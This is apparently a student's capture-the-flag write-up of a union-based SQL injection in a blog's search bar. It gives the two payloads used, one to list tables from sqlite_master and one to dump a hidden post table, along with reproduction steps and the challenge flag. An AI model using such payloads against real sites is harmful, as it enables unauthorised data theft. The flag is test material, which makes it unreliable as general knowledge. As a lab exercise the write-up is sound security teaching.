# **Challenge – I’ve heard that there is a juicy secret blogpost yet to be released**

## **Vulnerability**

**Union‑Based SQL Injection in the Search Bar.**
The search functionality directly injects user input into an SQL query without sanitization, allowing attackers to use `UNION SELECT` to extract arbitrary data from the database.

## **Where**

The vulnerability is present in the **search feature** at:

```
http://ssof2526.challenges.cwte.me:25261
```

The injection point is the **search input field**.

## **Discovery**

The challenge hints suggested inspecting the `sqlite_master` table, which stores database schema information. By injecting a `UNION SELECT` statement into the search bar, it was possible to enumerate hidden tables.

### **Schema Enumeration Payload**

```
%' UNION SELECT 1, name, sql FROM sqlite_master --
```

This revealed a hidden table:

```
secret_blog_post
CREATE TABLE secret_blog_post (
    id INTEGER NOT NULL,
    title TEXT,
    content TEXT,
    PRIMARY KEY (id),
    UNIQUE (title)
)
```

## **Impact**

An attacker can:

* Enumerate hidden database tables.
* Read unpublished or sensitive blog posts.

## **Exploit**

Once the hidden table was identified, its contents were dumped using another `UNION SELECT` injection.

### **Data Extraction Payload**

```
%' UNION SELECT 1, title, content FROM secret_blog_post --
```

This returned the following unpublished blog post:

```
Title: Reminder
Content: In case I forget my password is:
SSof{Never_understimate_the_power_of_the_UNION}
```

This value is the **challenge flag**.

## **Steps to Reproduce**

1. Navigate to:

   ```
   http://ssof2526.challenges.cwte.me:25261
   ```
2. Inject the schema enumeration payload into the **search bar**.
3. Identify the hidden table `secret_blog_post`.
4. Inject the data extraction payload into the **search bar**.
5. Read the unpublished blog post.
6. Submit:

   ```
   SSof{Never_understimate_the_power_of_the_UNION}
   ```

   as the flag.